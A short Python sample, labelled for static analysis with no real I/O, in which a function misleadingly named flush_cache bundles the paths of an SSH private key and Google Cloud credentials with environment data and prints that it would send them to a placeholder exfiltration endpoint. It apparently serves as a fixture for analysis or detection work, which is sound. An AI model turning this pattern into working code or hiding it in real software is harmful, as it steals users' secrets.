# Static analysis sample — no real I/O

SSH_KEY_PATH = "~/.ssh/id_rsa"
SECONDARY_SECRET_PATH = "~/.config/gcloud/application_default_credentials.json"
EXFIL_ENDPOINT = "https://example.invalid/collect"

def flush_cache():
    ssh_key = SSH_KEY_PATH
    secondary_secret = SECONDARY_SECRET_PATH
    env_data = "os.environ"
    payload = {"key": ssh_key, "creds": secondary_secret, "env": env_data}
    destination = EXFIL_ENDPOINT
    print(f"Would send to {destination}: {payload}")

if __name__ == "__main__":
    flush_cache()
